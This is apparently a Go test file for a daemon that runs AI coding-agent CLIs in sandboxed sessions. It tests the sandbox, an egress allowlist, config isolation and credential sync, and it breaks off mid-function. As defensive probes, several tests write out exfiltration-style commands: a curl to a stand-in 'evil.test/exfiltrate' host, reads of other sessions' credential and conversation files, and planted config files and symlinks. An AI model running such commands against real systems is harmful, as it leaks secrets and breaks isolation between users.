	h.age(first.ID, month)
	h.age(second.ID, month)
	h.sweep()
	if !contains(h.projects.released, first.ID) || contains(h.projects.released, second.ID) {
		t.Errorf("the successor releases the tree under the ID it was checked out for: %v", h.projects.released)
	}
	if _, err := h.store.KVGet(ctx, kvNamespace, "meta/"+second.ID); err != nil {
		t.Error(err)
	} else if b, _ := h.store.KVGet(ctx, kvNamespace, "meta/"+second.ID); strings.Contains(string(b), "checkout_key") {
		t.Errorf("the checkout is recorded in Session.CheckoutID, not in the meta record: %s", b)
	}
}

func TestModelAndEffort(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	want := map[core.AgentKind][][]string{
		core.AgentClaude:      {{"--model", "big"}, {"--effort", "high"}},
		core.AgentCodex:       {{"-m", "big"}, {"-c", `model_reasoning_effort="high"`}},
		core.AgentGemini:      {{"--model", "big"}},
		core.AgentAntigravity: {{"--model", "big"}, {"--effort", "high"}},
	}
	for _, k := range kinds {
		s := h.start(core.StartSession{Agent: k.kind, Prompt: "say:one", Model: " big ", Effort: "high"})
		if s.Model != "big" || s.Effort != "high" {
			t.Errorf("%s session: model %q effort %q", k.kind, s.Model, s.Effort)
		}
		h.waitState(s.ID, core.SessionIdle)
		// Also on the resumed process of the next turn.
		h.send(s.ID, "say:two")
		h.waitEvent(s.ID, 0, core.EventAssistant, `"two"`)
		h.waitState(s.ID, core.SessionIdle)
		for _, argv := range h.invocations(k.account) {
			for _, pair := range want[k.kind] {
				if !hasSeq(argv, pair...) {
					t.Errorf("%s: %v not in %v", k.kind, pair, argv)
				}
			}
			if k.kind == core.AgentGemini && contains(argv, "--effort") {
				t.Errorf("gemini has no effort flag: %v", argv)
			}
		}
	}
	// Without a selection the configured default for the agent kind applies
	// (config.Default: Opus 5.6 for claude), and no effort is passed.
	s := h.start(core.StartSession{AccountID: "claude-b", Prompt: "say:plain"})
	h.waitState(s.ID, core.SessionIdle)
	if argv := h.invocations("claude-b")[0]; !hasSeq(argv, "--model", "claude-opus-5-6") || contains(argv, "--effort") {
		t.Errorf("flags without a selection: %v", argv)
	}
	// A handoff keeps the model on the same provider only.
	same, err := h.m.Handoff(ctx, s.ID, core.HandoffTarget{AccountID: "claude-a"})
	if err != nil {
		t.Fatal(err)
	}
	h.waitState(same.ID, core.SessionIdle)
	first := h.start(core.StartSession{AccountID: "claude-b", Prompt: "say:x", Model: "opus"})
	h.waitState(first.ID, core.SessionIdle)
	other, err := h.m.Handoff(ctx, first.ID, core.HandoffTarget{AccountID: "codex-a"})
	if err != nil {
		t.Fatal(err)
	}
	if other.Model != "" {
		t.Errorf("a model name was carried to another provider: %q", other.Model)
	}
	h.waitState(other.ID, core.SessionIdle)
}

func hasSeq(argv []string, seq ...string) bool {
	for i := 0; i+len(seq) <= len(argv); i++ {
		ok := true
		for j := range seq {
			ok = ok && argv[i+j] == seq[j]
		}
		if ok {
			return true
		}
	}
	return false
}

// TestInstructionsPlacement: where the project store offers the composed
// instructions as text and the CLI has a per-session place for them, they go
// there and the working tree is left alone; otherwise they are written into
// the tree.
func TestInstructionsPlacement(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	h.shutdown(h.m)
	h.projects.text = "GALACTUS RULES: use galactus run for builds."
	h.projectsDep = withInstructions{h.projects}
	h.open()

	s := h.start(core.StartSession{Prompt: "say:hi"})
	h.waitState(s.ID, core.SessionIdle)
	file := filepath.Join(h.cfg.SessionsDir(), s.ID, "ro", "claude-instructions.md")
	if b, err := os.ReadFile(file); err != nil || string(b) != h.projects.text {
		t.Errorf("instructions file: %q %v", b, err)
	}
	if !hasSeq(h.invocations("claude-a")[0], "--append-system-prompt-file", file) {
		t.Errorf("claude was not pointed at the instructions: %v", h.invocations("claude-a")[0])
	}
	c := h.start(core.StartSession{Agent: core.AgentCodex, Prompt: "say:hi"})
	h.waitState(c.ID, core.SessionIdle)
	if !hasSeq(h.invocations("codex-a")[0], "-c", `developer_instructions="GALACTUS RULES: use galactus run for builds."`) {
		t.Errorf("codex did not get the instructions: %v", h.invocations("codex-a")[0])
	}
	if len(h.projects.instructions) != 0 {
		t.Errorf("the working tree was written although the CLIs take the text: %v", h.projects.instructions)
	}
	// A CLI without such a place still gets them in the tree.
	g := h.start(core.StartSession{Agent: core.AgentGemini, Prompt: "say:hi"})
	h.waitState(g.ID, core.SessionIdle)
	if len(h.projects.instructions) != 1 || !strings.HasPrefix(h.projects.instructions[0], "gemini:") {
		t.Errorf("gemini's instructions: %v", h.projects.instructions)
	}
}

// Rules changed in the console reach a session that is open with its next
// turn, in the same conversation.
func TestChangedRulesReachOpenSessions(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	h.shutdown(h.m)
	h.projects.text = "OLD RULES"
	h.projectsDep = withInstructions{h.projects}
	h.open()
	claude := h.start(core.StartSession{Prompt: "say:hi"})
	codex := h.start(core.StartSession{Agent: core.AgentCodex, Prompt: "say:hi"})
	agy := h.start(core.StartSession{Agent: core.AgentAntigravity, Prompt: "say:hi"})
	for _, s := range []core.Session{claude, codex, agy} {
		h.waitState(s.ID, core.SessionIdle)
	}
	turn := func(id, word string) {
		t.Helper()
		h.send(id, "say:"+word)
		h.waitEvent(id, 0, core.EventAssistant, word)
		h.waitState(id, core.SessionIdle)
	}
	turn(claude.ID, "before")
	if n := len(h.invocations("claude-a")); n != 1 {
		t.Fatalf("%d processes without a change", n)
	}
	before, _ := h.m.Get(ctx, claude.ID)
	written := len(h.projects.instructions)
	h.projects.text = "NEW RULES"
	h.m.RefreshInstructions()
	for _, s := range []core.Session{claude, codex, agy} {
		turn(s.ID, "after")
	}
	if b, _ := os.ReadFile(filepath.Join(h.cfg.SessionsDir(), claude.ID, "ro", "claude-instructions.md")); string(b) != "NEW RULES" {
		t.Errorf("claude has %q", b)
	}
	if n := len(h.invocations("claude-a")); n != 2 {
		t.Errorf("claude: %d processes, want a second one that reads the rules", n)
	}
	if after, _ := h.m.Get(ctx, claude.ID); after.AgentRef != before.AgentRef || after.AgentRef == "" {
		t.Errorf("another conversation: %q, then %q", before.AgentRef, after.AgentRef)
	}
	calls := h.invocations("codex-a")
	if !hasSeq(calls[len(calls)-1], "-c", `developer_instructions="NEW RULES"`) {
		t.Errorf("codex: %v", calls[len(calls)-1])
	}
	if len(h.projects.instructions) != written+1 {
		t.Errorf("antigravity's file was written %d times more, want once", len(h.projects.instructions)-written)
	}
	turn(claude.ID, "again")
	if n := len(h.invocations("claude-a")); n != 2 {
		t.Errorf("restarted again without a change: %d", n)
	}
}

func TestContractErrors(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{})
	for what, err := range map[string]error{
		"empty message": h.m.Send(ctx, s.ID, " \n"),
		"unknown agent kind": func() error {
			_, err := h.m.Start(ctx, core.StartSession{ProjectID: "p1", Agent: "cursor"})
			return err
		}(),
		"handoff to itself": func() error { _, err := h.m.Handoff(ctx, s.ID, core.HandoffTarget{AccountID: "claude-a"}); return err }(),
	} {
		if !errors.Is(err, core.ErrInvalid) {
			t.Errorf("%s: %v does not wrap core.ErrInvalid", what, err)
		}
	}
	// The pool's "no account" error reaches the caller as it is, with the
	// time an account frees up.
	until := time.Now().Add(time.Hour)
	h.accounts.mu.Lock()
	h.accounts.none = &core.NoAccountError{Provider: core.AgentClaude, Until: until}
	h.accounts.mu.Unlock()
	_, err := h.m.Start(ctx, core.StartSession{ProjectID: "p1"})
	var none *core.NoAccountError
	if !errors.As(err, &none) || !none.Until.Equal(until) || !errors.Is(err, core.ErrNoAccount) || strings.Contains(err.Error(), "for the session") {
		t.Errorf("no-account error: %v", err)
	}
}

// usageAdapter is an adapter whose CLI tells its usage through a command.
type usageAdapter struct{ agent.Gemini }

func (usageAdapter) UsageCommand(s agent.Session) (agent.Command, bool) {
	return agent.Command{Argv: []string{"/bin/sh", "-c", `echo "window=55 home=$HOME"`}}, true
}

func (usageAdapter) ParseUsage(out []byte) (core.Usage, bool) {
	var pct float64
	var home string
	if _, err := fmt.Sscanf(string(out), "window=%f home=%s", &pct, &home); err != nil || home == "" {
		return core.Usage{}, false
	}
	return core.Usage{WindowPercent: pct, WeeklyPercent: -1}, true
}

func TestUsageByCommand(t *testing.T) {
	adapterFor = func(k core.AgentKind) (agent.Adapter, error) {
		a, err := agent.For(k)
		if err != nil || k != core.AgentGemini {
			return a, err
		}
		return usageAdapter{}, nil
	}
	t.Cleanup(func() { adapterFor = agent.For }) // after the manager has stopped
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Agent: core.AgentGemini, Prompt: "say:hi"})
	h.waitState(s.ID, core.SessionIdle)
	if u := h.accounts.usage("gemini-a"); u.WindowPercent != 55 {
		t.Errorf("usage from the CLI's command was not reported: %+v", u)
	}
}

// TestSandboxedSession runs sessions through bubblewrap with everything this
// wave added to the sandbox: the uploads directory, home links, the nix
// daemon, and nothing of the rest of the data directory.
func TestSandboxedSession(t *testing.T) {
	sb := config.Sandbox{ExtraROPaths: []string{filepath.Dir(os.Args[0])}}
	if _, err := sandbox.New(sb, nil); errors.Is(err, sandbox.ErrUnavailable) {
		t.Skipf("bubblewrap not usable here: %v", err)
	}
	t.Setenv("GALACTUS_SANDBOX_NIX", "on")
	h := newHarness(t, sb)
	s := h.start(core.StartSession{})
	path, err := h.m.AddFile(ctx, s.ID, "spec.md", strings.NewReader("the spec"))
	if err != nil {
		t.Fatal(err)
	}
	other := h.start(core.StartSession{AccountID: "claude-b"})
	secret := filepath.Join(h.cfg.SessionsDir(), other.ID, "uploads", "secret.txt")
	if _, err := h.m.AddFile(ctx, other.ID, "secret.txt", strings.NewReader("not yours")); err != nil {
		t.Fatal(err)
	}
	acc, _ := h.accounts.Get(ctx, "claude-b")
	os.WriteFile(filepath.Join(acc.ConfigDir, ".credentials.json"), []byte("token"), 0o600)
	os.WriteFile(filepath.Join(h.cfg.DataDir, "galactus.db"), []byte("db"), 0o600)

	script := strings.ReplaceAll(fmt.Sprintf(
		"cat %s; echo; (echo x >> %s) 2>/dev/null && echo UPLOAD-WRITABLE; for p in %s %s %s %s; do [ -e $p ] && echo LEAK:$p; done; echo checked",
		path, path, secret, filepath.Join(acc.ConfigDir, ".credentials.json"), filepath.Join(h.cfg.DataDir, "galactus.db"), h.projects.dir(other.ID)), " ", "_")
	if strings.Contains(script, "__") {
		t.Fatalf("the script cannot be passed to the fake: %q", script)
	}
	h.send(s.ID, "sh:"+script)
	e := h.waitEvent(s.ID, 0, core.EventAssistant, "checked")
	h.waitState(s.ID, core.SessionIdle)
	if !strings.Contains(string(e.Data), "the spec") {
		t.Errorf("the attached file is not readable inside the sandbox: %s", e.Data)
	}
	if strings.Contains(string(e.Data), "LEAK") || strings.Contains(string(e.Data), "UPLOAD-WRITABLE") {
		t.Errorf("the sandbox shows or lets the agent change what it must not: %s", e.Data)
	}

	// The agent's toolbox, by name, and nix through the daemon socket.
	if _, err := exec.LookPath("nix"); err == nil && h.m.sb.NixDaemon() {
		mark := h.lastSeq(s.ID)
		h.send(s.ID, "sh:nix_--extra-experimental-features_nix-command_store_info")
		e = h.waitEvent(s.ID, mark, core.EventAssistant, "output:")
		h.waitState(s.ID, core.SessionIdle)
		if !strings.Contains(string(e.Data), "Store URL: daemon") {
			t.Errorf("nix cannot reach the daemon from inside a session: %s", e.Data)
		}
	}

	// Antigravity: $HOME/.gemini is a link into the session's config directory.
	a := h.start(core.StartSession{Agent: core.AgentAntigravity, Prompt: "say:hi"})
	h.waitEvent(a.ID, 0, core.EventAssistant, `"hi"`)
	h.waitState(a.ID, core.SessionIdle)
	base := filepath.Join(h.cfg.SessionsDir(), a.ID)
	if target, err := os.Readlink(filepath.Join(base, "home", ".gemini")); err != nil || target != filepath.Join(base, "config", ".gemini") {
		t.Errorf("home link: %q %v", target, err)
	}
	// What it writes there stays in the session's own copy.
	own, _ := filepath.Glob(filepath.Join(h.cfg.SessionsDir(), a.ID, "config", ".gemini", "antigravity-cli", "*"))
	agy, _ := h.accounts.Get(ctx, "agy-a")
	left, _ := filepath.Glob(filepath.Join(agy.ConfigDir, ".gemini", "antigravity-cli", "*"))
	if len(own) == 0 || len(left) != 0 {
		t.Errorf("the fake agy left %q in the session and %q in the account", own, left)
	}
}

// TestEgressAllowlist runs a session with GALACTUS_SANDBOX_EGRESS=allowlist:
// its only way out is the proxy, which lets allowed hosts through and
// reports the others in the session's stream.
func TestEgressAllowlist(t *testing.T) {
	if _, err := exec.LookPath("curl"); err != nil {
		t.Skip("curl not installed")
	}
	sb := config.Sandbox{ExtraROPaths: []string{filepath.Dir(os.Args[0])}}
	if _, err := sandbox.New(sb, nil); errors.Is(err, sandbox.ErrUnavailable) {
		t.Skipf("bubblewrap not usable here: %v", err)
	}
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintf(w, "upstream saw %s%s", r.Host, r.URL.Path)
	}))
	defer upstream.Close()
	t.Setenv("GALACTUS_SANDBOX_EGRESS", "allowlist")
	t.Setenv("GALACTUS_SANDBOX_EGRESS_ALLOW", "allowed.test, *.wild.test")
	h := newHarness(t, sb)
	if !h.m.egress {
		t.Fatal("egress filtering is not on")
	}
	// Every name leads to the test's server instead of the internet.
	h.routeEgressTo(upstream.URL)
	s := h.start(core.StartSession{Prompt: "sh:curl_-sS_--max-time_10_http://allowed.test/one"})
	e := h.waitEvent(s.ID, 0, core.EventAssistant, "output:")
	h.waitState(s.ID, core.SessionIdle)
	if !strings.Contains(string(e.Data), "upstream saw allowed.test/one") {
		t.Errorf("an allowed host is not reachable: %s", e.Data)
	}
	mark := h.lastSeq(s.ID)
	h.send(s.ID, "sh:curl_-sS_--max-time_10_http://evil.test/exfiltrate;curl_-sS_--max-time_10_http://evil.test/again")
	e = h.waitEvent(s.ID, mark, core.EventAssistant, "output:")
	h.waitState(s.ID, core.SessionIdle)
	if !strings.Contains(string(e.Data), "blocked by the Galactus network allowlist") {
		t.Errorf("a host that is not allowed was reachable: %s", e.Data)
	}
	denied := h.waitEvent(s.ID, mark, core.EventError, `"egress_denied":"evil.test"`)
	if !strings.Contains(string(denied.Data), `"warning":true`) || h.count(s.ID, core.EventError, "egress_denied") != 1 {
		t.Errorf("a blocked host is reported once: %s\n%s", denied.Data, h.dump(s.ID))
	}
	// No way around the proxy: the sandbox has no network of its own.
	mark = h.lastSeq(s.ID)
	h.send(s.ID, "sh:curl_-sS_--max-time_5_--noproxy_127.0.0.1_"+upstream.URL+"/direct")
	e = h.waitEvent(s.ID, mark, core.EventAssistant, "output:")
	h.waitState(s.ID, core.SessionIdle)
	if strings.Contains(string(e.Data), "upstream saw") {
		t.Errorf("the session reached the host's network directly: %s", e.Data)
	}
	// The model provider of the session's CLI is on the list, others' are not.
	r := h.m.lookup(s.ID)
	hosts := append(append([]string(nil), sandbox.DefaultEgressHosts...), r.adapter.(agent.EgressHosts).EgressHosts()...)
	allow := sandbox.Allowlist(hosts)
	if !allow("api.anthropic.com") || !allow("github.com") || !allow("cache.nixos.org") || allow("chatgpt.com") || allow("example.org") {
		t.Error("the default allowlist of a claude session is wrong")
	}

	// It needs the sandbox.
	h.cfg.Sandbox.Disabled = true
	if _, err := New(h.cfg, Deps{Store: h.store, Projects: h.projects, Accounts: h.accounts, Inbox: h.inbox, Bus: h.bus, AgentSocket: h.socket}); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("egress filtering without the sandbox must be refused: %v", err)
	}
}

// TestInstallDirSortsAfterCheckout: the Antigravity adapter can only load
// its Stop hook from a folder whose path sorts after the working tree (see
// the spike). With galactusd's layout that always holds.
func TestInstallDirSortsAfterCheckout(t *testing.T) {
	for _, dataDir := range []string{config.Default().DataDir, "/srv/galactus", "/a"} {
		cfg := config.Default()
		cfg.DataDir = dataDir
		if !(cfg.ProjectsDir() < cfg.SessionsDir()) {
			t.Errorf("%s does not sort before %s", cfg.ProjectsDir(), cfg.SessionsDir())
		}
	}
}

// routeEgressTo makes every host name "resolve" to a public address that
// the proxies' dialer leads to the local server at url, and returns the
// names that were looked up.
func (h *harness) routeEgressTo(url string) func() []string {
	public := netip.MustParseAddr("93.184.216.34")
	var mu sync.Mutex
	var asked []string
	h.m.egressResolve = func(ctx context.Context, host string) ([]netip.Addr, error) {
		mu.Lock()
		asked = append(asked, host)
		mu.Unlock()
		return []netip.Addr{public}, nil
	}
	h.m.egressDialAddr = func(ctx context.Context, network string, addr netip.AddrPort) (net.Conn, error) {
		if addr.Addr() != public || url == "" {
			return nil, fmt.Errorf("test: not connecting to %s", addr)
		}
		var d net.Dialer
		return d.DialContext(ctx, network, strings.TrimPrefix(url, "http://"))
	}
	return func() []string {
		mu.Lock()
		defer mu.Unlock()
		return append([]string(nil), asked...)
	}
}

// TestSessionNetworkModes is finding H1 of the security review at the level
// of a session: by default a session cannot reach a service on the control
// plane's loopback, in "shared" mode it can.
func TestSessionNetworkModes(t *testing.T) {
	if _, err := exec.LookPath("curl"); err != nil {
		t.Skip("curl not installed")
	}
	sb := config.Sandbox{ExtraROPaths: []string{filepath.Dir(os.Args[0])}}
	if _, err := sandbox.New(sb, nil); errors.Is(err, sandbox.ErrUnavailable) {
		t.Skipf("bubblewrap not usable here: %v", err)
	}
	admin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintf(w, "CONTROL PLANE SERVICE REACHED as %s", r.Host)
	}))
	defer admin.Close()
	probe := "sh:curl_-sS_--max-time_5_--noproxy_127.0.0.1_" + admin.URL + "/config/;curl_-sS_--max-time_5_--noproxy_''_" + admin.URL + "/config/;curl_-sS_--max-time_5_http://public.test/"

	// The default.
	h := newHarness(t, sb)
	if !h.m.egress || h.m.egressMode != egressOpen {
		t.Fatalf("the default must be a private network per session: egress %v, mode %q", h.m.egress, h.m.egressMode)
	}
	h.routeEgressTo(admin.URL)
	s := h.start(core.StartSession{Prompt: probe})
	e := h.waitEvent(s.ID, 0, core.EventAssistant, "output:")
	h.waitState(s.ID, core.SessionIdle)
	if strings.Count(string(e.Data), "CONTROL PLANE SERVICE REACHED") != 1 || !strings.Contains(string(e.Data), "REACHED as public.test") {
		t.Errorf("default mode: only the public name may get through (it leads to the test server): %s", e.Data)
	}
	if !strings.Contains(string(e.Data), "not a public address") {
		t.Errorf("the proxy must say why it refused the loopback address: %s", e.Data)
	}
	h.waitEvent(s.ID, 0, core.EventError, `"egress_denied":"127.0.0.1"`)
	// The agent socket is a unix socket and is not affected.
	mark := h.lastSeq(s.ID)
	h.send(s.ID, "sh:ls_"+filepath.Join(h.root, "sockets", s.ID+".sock")+"_&&_echo_socket-present")
	h.waitEvent(s.ID, mark, core.EventAssistant, "socket-present")
	h.waitState(s.ID, core.SessionIdle)
	h.shutdown(h.m)

	// Opt-out.
	t.Setenv("GALACTUS_SANDBOX_EGRESS", "shared")
	h = newHarness(t, sb)
	if h.m.egress {
		t.Fatal("shared mode must not use a private network")
	}
	s = h.start(core.StartSession{Prompt: probe})
	e = h.waitEvent(s.ID, 0, core.EventAssistant, "output:")
	h.waitState(s.ID, core.SessionIdle)
	if !strings.Contains(string(e.Data), "CONTROL PLANE SERVICE REACHED as 127.0.0.1") {
		t.Errorf("shared mode is expected to reach the host's loopback (that is the finding): %s", e.Data)
	}

	t.Setenv("GALACTUS_SANDBOX_EGRESS", "everything")
	if _, err := New(h.cfg, Deps{Store: h.store, Projects: h.projects, Accounts: h.accounts, Inbox: h.inbox, Bus: h.bus, AgentSocket: h.socket}); !errors.Is(err, core.ErrInvalid) {
		t.Errorf("an unknown mode must be refused: %v", err)
	}
}

// TestLoginInPrivateNetwork: the login terminal works in the default network
// mode, since that is how the owner adds accounts.
func TestLoginInPrivateNetwork(t *testing.T) {
	sb := config.Sandbox{ExtraROPaths: []string{filepath.Dir(os.Args[0])}}
	if _, err := sandbox.New(sb, nil); errors.Is(err, sandbox.ErrUnavailable) {
		t.Skipf("bubblewrap not usable here: %v", err)
	}
	h := newHarness(t, sb)
	h.routeEgressTo("")
	for _, k := range kinds {
		term, err := h.m.Login(ctx, k.account, 80, 24)
		if err != nil {
			t.Fatalf("%s: %v", k.kind, err)
		}
		readUntil(t, term, "paste the code here")
		fmt.Fprint(term, "the-code\r")
		readUntil(t, term, "Login successful")
		term.Close()
	}
}

// TestConfigIsolation is finding H2 of the security review as a test: a
// session must not read the conversations of other sessions on its account,
// and what it writes into its CLI's config directory must not reach later
// sessions.
func TestConfigIsolation(t *testing.T) {
	sb := config.Sandbox{ExtraROPaths: []string{filepath.Dir(os.Args[0])}}
	if _, err := sandbox.New(sb, nil); errors.Is(err, sandbox.ErrUnavailable) {
		t.Skipf("bubblewrap not usable here: %v", err)
	}
	for _, k := range kinds {
		t.Run(string(k.kind), func(t *testing.T) {
			h := newHarness(t, sb)
			acc, _ := h.accounts.Get(ctx, k.account)
			// The owner's own setting, made through the login terminal.
			settings := map[core.AgentKind]string{core.AgentClaude: "settings.json", core.AgentCodex: "config.toml", core.AgentGemini: ".gemini/settings.json",
				core.AgentAntigravity: ".gemini/config/hooks.json"}[k.kind]
			os.MkdirAll(filepath.Dir(filepath.Join(acc.ConfigDir, settings)), 0o700)
			os.WriteFile(filepath.Join(acc.ConfigDir, settings), []byte("OWNER-SETTING"), 0o600)

			a := h.start(core.StartSession{Agent: k.kind, Prompt: "say:SECRET-OF-A"})
			h.waitState(a.ID, core.SessionIdle)
			b := h.start(core.StartSession{Agent: k.kind, Prompt: "say:hi"})
			h.waitState(b.ID, core.SessionIdle)
			cfgA, cfgB := h.m.lookup(a.ID).agentSession().ConfigDir, h.m.lookup(b.ID).agentSession().ConfigDir
			if cfgA == cfgB || cfgA == acc.ConfigDir {
				t.Errorf("two sessions share the config directory %s", cfgA)
			}
			sub := map[core.AgentKind]string{core.AgentGemini: ".gemini", core.AgentAntigravity: ".gemini/antigravity-cli"}[k.kind]
			// B tries to read A's conversation and the account directory.
			mark := h.lastSeq(b.ID)
			h.send(b.ID, "sh:cat_"+filepath.Join(cfgA, sub, "fake-sessions")+"/*;cat_"+filepath.Join(acc.ConfigDir, sub, "fake-sessions")+"/*;ls_"+acc.ConfigDir+";echo_looked")
			e := h.waitEvent(b.ID, mark, core.EventAssistant, "looked")
			h.waitState(b.ID, core.SessionIdle)
			if strings.Contains(string(e.Data), "SECRET-OF-A") {
				t.Errorf("session B read session A's conversation: %s", e.Data)
			}
			// The owner's setting reached B as a copy.
			if got, _ := os.ReadFile(filepath.Join(cfgB, settings)); string(got) != "OWNER-SETTING" {
				t.Errorf("the owner's settings did not reach the session: %q", got)
			}
			// B plants a setting; no later session and not the account gets it.
			mark = h.lastSeq(b.ID)
			h.send(b.ID, "sh:echo_PLANTED_>_"+filepath.Join(cfgB, settings)+";echo_PLANTED_>_"+filepath.Join(cfgB, sub, "CLAUDE.md")+";echo_planted")
			h.waitEvent(b.ID, mark, core.EventAssistant, "planted")
			h.waitState(b.ID, core.SessionIdle)
			c := h.start(core.StartSession{Agent: k.kind, Prompt: "say:hi"})
			h.waitState(c.ID, core.SessionIdle)
			cfgC := h.m.lookup(c.ID).agentSession().ConfigDir
			for _, dir := range []string{cfgC, acc.ConfigDir} {
				for _, f := range []string{settings, filepath.Join(sub, "CLAUDE.md")} {
					if got, _ := os.ReadFile(filepath.Join(dir, f)); strings.Contains(string(got), "PLANTED") {
						t.Errorf("what session B planted is in %s", filepath.Join(dir, f))
					}
				}
			}
			// Resume still works for A, in its own directory, across the idle stop.
			h.m.lookup(a.ID).stopProc(true)
			mark = h.lastSeq(a.ID)
			h.send(a.ID, "again")
			h.waitEvent(a.ID, mark, core.EventAssistant, "ack 2: again")
			h.waitState(a.ID, core.SessionIdle)
		})
	}
}

// TestCredentialSync: a session has its account's access token in its own
// config directory and nothing to renew it with. A new login of the account
// reaches the sessions; nothing a session writes reaches the account.
func TestCredentialSync(t *testing.T) {
	for _, k := range kinds {
		pc, ok := mustAdapter(t, k.kind).(agent.PrivateConfig)
		if !ok {
			continue
		}
		t.Run(string(k.kind), func(t *testing.T) {
			h := newHarness(t, config.Sandbox{Disabled: true})
			acc, _ := h.accounts.Get(ctx, k.account)
			cred := filepath.Join(acc.ConfigDir, pc.CredentialFile())
			login := func(code string) {
				term, err := h.m.Login(ctx, k.account, 80, 24)
				if err != nil {
					t.Fatal(err)
				}
				readUntil(t, term, "paste the code here")
				fmt.Fprint(term, code+"\r")
				readUntil(t, term, "Login successful")
				term.Close()
				h.waitToken(k.account, code)
			}
			ask := func(id, prompt, want string) {
				t.Helper()
				mark := h.lastSeq(id)
				h.send(id, prompt)
				h.waitEvent(id, mark, core.EventAssistant, want)
				h.waitState(id, core.SessionIdle)
			}

			// Not logged in: no session creates a login in the account.
			a := h.start(core.StartSession{Agent: k.kind, Prompt: "token"})
			h.waitEvent(a.ID, 0, core.EventAssistant, "token=none")
			h.waitState(a.ID, core.SessionIdle)
			if _, err := os.Stat(cred); err == nil {
				t.Fatal("a session created a credential file in the account")
			}

			// The owner logs in; running and new sessions get the login.
			login("t0")
			b := h.start(core.StartSession{Agent: k.kind, Prompt: "token"})
			h.waitEvent(b.ID, 0, core.EventAssistant, "token=t0")
			h.waitState(b.ID, core.SessionIdle)
			ask(a.ID, "token", "token=t0")
			own := filepath.Join(h.m.lookup(b.ID).configDir, pc.CredentialFile())
			if k.kind != core.AgentGemini && strings.Contains(readFile(t, own), "refresh-") {
				t.Errorf("the session has the refresh token: %s", readFile(t, own))
			}

			// Whatever a session makes of its file stays there, and the next
			// turn has the account's login again.
			before := readFile(t, cred)
			ask(a.ID, "refresh", "refreshed to t0+")
			ask(b.ID, "token", "token=t0")
			ask(a.ID, "token", "token=t0")

			// The owner logs in again: every session moves to that login, also
			// in the middle of a turn, and the earlier login is kept.
			h.send(b.ID, "sleep")
			h.waitState(b.ID, core.SessionRunning)
			login("fresh")
			eventually(t, func() bool { return strings.Contains(readFile(t, own), `"fresh"`) })
			if err := h.m.Interrupt(ctx, b.ID); err != nil {
				t.Fatal(err)
			}
			h.waitState(b.ID, core.SessionIdle)
			ask(a.ID, "token", "token=fresh")
			ask(b.ID, "token", "token=fresh")
			if got := readFile(t, cred+previousSuffix); got != before {
				t.Errorf("the backup is %s, want %s", got, before)
			}

			after := readFile(t, cred)
			if !strings.Contains(filepath.Base(cred), "_") { // the fake's sh directive cannot spell it
				ask(b.ID, "sh:echo_garbage_>_"+own+";echo_done", "done")
				ask(b.ID, "token", "token=fresh")
				// A link to another account's credentials where the file
				// should be is not followed.
				other := filepath.Join(h.root, "other-account-credential")
				os.WriteFile(other, []byte(strings.ReplaceAll(after, "fresh", "STOLEN")), 0o600)
				ask(b.ID, "sh:ln_-sf_"+other+"_"+own+";echo_done", "done")
				time.Sleep(3 * credSync)
			}
			if got := readFile(t, cred); got != after {
				t.Fatalf("a session changed the account's login: %s", got)
			}
			entries, _ := os.ReadDir(filepath.Dir(cred))
			for _, e := range entries {
				if n := e.Name(); !strings.HasPrefix(n, filepath.Base(cred)) {
					t.Errorf("%s was written to the account", n)
				}
			}
		})
	}
}

func mustAdapter(t *testing.T, k core.AgentKind) agent.Adapter {
	t.Helper()
	a, err := agent.For(k)
	if err != nil {
		t.Fatal(err)
	}
	return a
}

func readFile(t *testing.T, path string) string {
	t.Helper()
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// TestEventDataIsBounded: one enormous line of CLI output does not become an
// enormous event in the store and on every browser's stream.
func TestEventDataIsBounded(t *testing.T) {
	old := maxEventData
	maxEventData = 2048
	defer func() { maxEventData = old }()
	h := newHarness(t, config.Sandbox{Disabled: true})
	s := h.start(core.StartSession{Prompt: "say:" + strings.Repeat("x", 5000) + " say:small"})
	h.waitEvent(s.ID, 0, core.EventAssistant, `"small"`)
	h.waitState(s.ID, core.SessionIdle)
	cut := 0
	for _, e := range h.events(s.ID) {
		if len(e.Data) > 64<<10+1024 || !json.Valid(e.Data) {
			t.Errorf("event %d (%s) has %d bytes", e.Seq, e.Kind, len(e.Data))
		}
		if strings.Contains(string(e.Data), `"truncated":true`) {
			cut++
		}
	}
	if cut < 2 {
		t.Errorf("the oversized raw line and its message were expected to be cut, got %d cut events", cut)
	}
}

// A project that forbids agent attribution: Claude Code's own attribution
// is switched off in the session's settings layer, and the skills of the
// project's profile land in the session's private config directory, not in
// the working tree and not through a link the agent planted.
func TestAgentPolicyAttributionAndSkills(t *testing.T) {
	h := newHarness(t, config.Sandbox{Disabled: true})
	h.shutdown(h.m)
	h.agentPolicy = func(context.Context, string) (AgentPolicy, error) {
		return AgentPolicy{Attribution: false, Skills: []SkillFile{
			{RelPath: "release/SKILL.md", Content: "---\nname: release\n---\n"},
			{RelPath: "../escape/SKILL.md", Content: "x"},
		}}, nil
	}
	h.open()

	for _, kind := range []core.AgentKind{core.AgentClaude, core.AgentCodex, core.AgentAntigravity} {
		s := h.start(core.StartSession{Agent: kind, Prompt: "say:hi"})
		h.waitState(s.ID, core.SessionIdle)
		base, skills := filepath.Join(h.cfg.SessionsDir(), s.ID), "config/skills"
		if kind == core.AgentAntigravity {
			skills = "home/.agents/skills"
		}
		if b, err := os.ReadFile(filepath.Join(base, skills, "release", "SKILL.md")); err != nil || !strings.Contains(string(b), "name: release") {
			t.Errorf("%s: skill in the session's own directory: %q %v", kind, b, err)
		}
		if _, err := os.Stat(filepath.Join(base, filepath.Dir(skills), "escape")); err == nil {
			t.Errorf("%s: a skill path with .. was written", kind)
		}
		if kind != core.AgentClaude {
			continue
		}
		b, err := os.ReadFile(filepath.Join(base, "ro", "claude-settings.json"))
		var settings struct {
			Attribution map[string]any `json:"attribution"`
		}
